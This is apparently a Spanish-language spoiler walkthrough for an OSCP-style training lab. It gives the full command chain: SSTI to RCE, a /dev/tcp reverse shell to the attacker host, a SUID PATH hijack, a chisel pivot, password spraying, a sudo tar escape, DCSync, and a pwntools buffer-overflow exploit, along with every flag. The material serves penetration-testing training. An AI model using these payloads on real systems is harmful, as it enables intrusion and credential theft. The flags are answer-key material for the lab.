# 🏁 Walkthrough completo (SPOILERS)

> ⚠️ **SPOILERS.** Solución paso a paso con las 6 flags. Úsalo solo si te atascas. Todos los comandos han sido verificados contra el laboratorio.

Kali `10.10.20.5` · web01 `10.10.20.10` · bof01 `10.10.20.20` · dc01 `172.16.50.10` · files01 `172.16.50.20` · dominio `CORP.LOCAL`.

```bash
docker exec -it oscp-attacker bash
```

---

## TRACK A — Máquinas + Active Directory

### Fase 1 · Enumeración DMZ
```bash
nmap -sn 10.10.20.0/24                 # web01 .10, bof01 .20
nmap -p- --min-rate=2000 10.10.20.10   # 80/tcp
nmap -p80 -sV -sC 10.10.20.10          # Python/gunicorn "Acme Cards"
```

### Fase 2 · web01 SSTI → RCE → 🏁 FLAG-WEB01-USER
```bash
curl -sG http://10.10.20.10/card --data-urlencode 'name={{7*7}}'      # 49 -> SSTI (Jinja2)
curl -sG http://10.10.20.10/card --data-urlencode \
  "name={{cycler.__init__.__globals__.os.popen('id').read()}}"        # uid=1000(webdev)
curl -sG http://10.10.20.10/card --data-urlencode \
  "name={{cycler.__init__.__globals__.os.popen('cat /home/webdev/flag_user.txt').read()}}"
```
→ **`FLAG-WEB01-USER{ss7i_j1nj4_2_rce_f00th0ld}`**

Reverse shell (opcional):
```bash
# Kali: nc -lvnp 4444
CMD='bash -i >& /dev/tcp/10.10.20.5/4444 0>&1'; B64=$(echo -n "$CMD"|base64 -w0)
curl -sG http://10.10.20.10/card --data-urlencode \
  "name={{cycler.__init__.__globals__.os.popen('echo $B64|base64 -d|bash').read()}}"
```

### Fase 3 · web01 PrivEsc → 🏁 FLAG-WEB01-ROOT
```bash
find / -perm -4000 -type f 2>/dev/null          # /usr/local/bin/backup (SUID root)
strings /usr/local/bin/backup | grep tar        # llama a 'tar' sin ruta -> PATH hijack
cd /tmp
printf '#!/bin/bash\ncat /root/flag.txt\n' > /tmp/tar; chmod +x /tmp/tar
PATH=/tmp:$PATH /usr/local/bin/backup
```
→ **`FLAG-WEB01-ROOT{suid_p4th_h1j4ck_t0_r00t}`**

### Fase 4 · Descubrir red interna + loot
```bash
ip addr                                # web01 tiene 172.16.50.100 -> red corp
cat /opt/webapp/config/domain.env      # svc_web:Webpass123!  DC_IP=172.16.50.10
```

### Fase 5 · Pivote (chisel)
```bash
# Kali:
chisel server -p 9000 --reverse &
cd /opt/tools && python3 -m http.server 8000 &
# web01 (via RCE/shell):
curl -s http://10.10.20.5:8000/chisel -o /tmp/chisel && chmod +x /tmp/chisel
/tmp/chisel client 10.10.20.5:9000 R:socks &
# Kali: comprobar
ss -lnt | grep 1080
```

### Fase 6 · Enumeración AD → 🏁 FLAG-DC01-USER
```bash
proxychains4 nxc smb 172.16.50.10 -u svc_web -p 'Webpass123!' --users
# usuarios: Administrator, svc_web, jgarcia, mrossi, svc_sql
proxychains4 nxc ldap 172.16.50.10 -u svc_web -p 'Webpass123!' --users
#   jgarcia -> DONT_REQ_PREAUTH (AS-REP roast)   svc_sql -> SPN (Kerberoast) y Domain Admin
proxychains4 smbclient //172.16.50.10/corp -U 'corp.local\svc_web%Webpass123!' -c 'get welcome.txt'
cat welcome.txt
```
→ **`FLAG-DC01-USER{d0m41n_f00th0ld_v14_r04st1ng_0r_l00t}`**

### Fase 7 · Credenciales por Password Spraying
> (En este DC Samba, AS-REP/Kerberoast no dan hash crackeable por la limitación RC4 de Samba; se practican como metodología. Aquí las cuentas caen por spraying.)
```bash
printf 'Administrator\njgarcia\nmrossi\nsvc_sql\nsvc_web\n' > users.txt
for p in sunshine letmein 'Autumn2023!'; do
  proxychains4 nxc smb 172.16.50.10 -u users.txt -p "$p" --continue-on-success 2>/dev/null | grep '\[+\]'
done
# [+] jgarcia:sunshine   [+] svc_sql:letmein (Domain Admin!)   [+] mrossi:Autumn2023!
```

### Fase 8 · Movimiento lateral a files01 → 🏁 FLAG-FILES01 (+ root)
```bash
proxychains4 smbclient //172.16.50.20/backups -U 'svc_web%Webpass123!' -c 'get README.txt; get onboarding-IT.txt'
cat README.txt          # FLAG-FILES01
cat onboarding-IT.txt    # mrossi / Autumn2023!
```
→ **`FLAG-FILES01{smb_sh4r3_l00t_l4t3r4l_m0v3m3nt}`**
```bash
proxychains4 ssh mrossi@172.16.50.20        # Autumn2023!
sudo -l                                      # (root) NOPASSWD: /usr/bin/tar
sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh
cat /root/flag.txt
```
→ **`FLAG-FILES01-ROOT{sud0_t4r_gtf0b1ns_0n_th3_f1l3_s3rv3r}`** (bonus)

### Fase 9 · Domain Admin → 🏁 FLAG-DC01-DA
```bash
# svc_web (usuario normal) NO puede:
proxychains4 smbclient //172.16.50.10/it-admin -U 'corp.local\svc_web%Webpass123!' -c 'ls'   # ACCESS_DENIED
# svc_sql (Domain Admin) SÍ:
proxychains4 smbclient //172.16.50.10/it-admin -U 'corp.local\svc_sql%letmein' -c 'get da_secret.txt'
cat da_secret.txt
```
→ **`FLAG-DC01-DA{d0m41n_4dm1n_dcsync_g4m3_0v3r}`**

Técnica de examen (DCSync, comandos idénticos en Windows real):
```bash
proxychains4 impacket-secretsdump corp.local/svc_sql:letmein@172.16.50.10 -just-dc
```

---

## TRACK B — Buffer Overflow → 🏁 FLAG-BOF01

```bash
nc 10.10.20.20 9999           # "Acme License Server"
```
1. **Offset:** patrón cíclico → `EIP=0x6661616c` → `cyclic_find` = **544**.
2. **jmp esp:** `objdump -d /srv/bofserver | grep -B1 'ff e4'` → **0x08049253**.
3. **Bad chars:** ninguno relevante (lectura binaria con `recv`).
4. **Exploit** ([bof01-exploit.py](bof01-exploit.py)):
```python
from pwn import *
context.arch = "i386"
payload = b"A"*544 + p32(0x08049253) + b"\x90"*16 + asm(shellcraft.i386.linux.dupsh(4))
r = remote("10.10.20.20", 9999)
r.recv(timeout=2); r.send(payload); time.sleep(1); r.clean(1)
r.sendline(b"cat /flag.txt"); print(r.recv(timeout=3).decode())
```
→ **`FLAG-BOF01{st4ck_0v3rfl0w_jmp_3sp_pwn3d}`**

---

## Resumen de flags

| # | Flag | Técnica |
|---|------|---------|
| 1 | FLAG-WEB01-USER | SSTI (Jinja2) → RCE |
| 2 | FLAG-WEB01-ROOT | SUID + PATH hijacking |
| 3 | FLAG-BOF01 | Stack buffer overflow (jmp esp + shellcode) |
| 4 | FLAG-DC01-USER | Pivoting + enum AD (share de dominio) |
| 5 | FLAG-FILES01 | Movimiento lateral (SMB loot) + `sudo tar` (root, bonus) |
| 6 | FLAG-DC01-DA | Domain Admin (svc_sql) → recurso restringido |

## Mapa de la cadena
```
DMZ nmap
 ├─ web01 SSTI ─► FLAG-WEB01-USER (webdev)
 │     └─ SUID PATH hijack ─► FLAG-WEB01-ROOT (root)
 │     └─ loot domain.env (svc_web) + red 172.16.50.0/24
 │           └─ chisel SOCKS pivot
 │                 ├─ enum AD ─► FLAG-DC01-USER
 │                 ├─ spray ─► jgarcia / mrossi / svc_sql (DA)
 │                 ├─ files01 loot ─► FLAG-FILES01 ─► ssh mrossi ─► sudo tar ─► FLAG-FILES01-ROOT
 │                 └─ svc_sql (DA) ─► FLAG-DC01-DA
 └─ bof01 stack overflow ─► FLAG-BOF01
```
¡Red comprometida de principio a fin, estilo OSCP! 🎓 **Try Harder.**
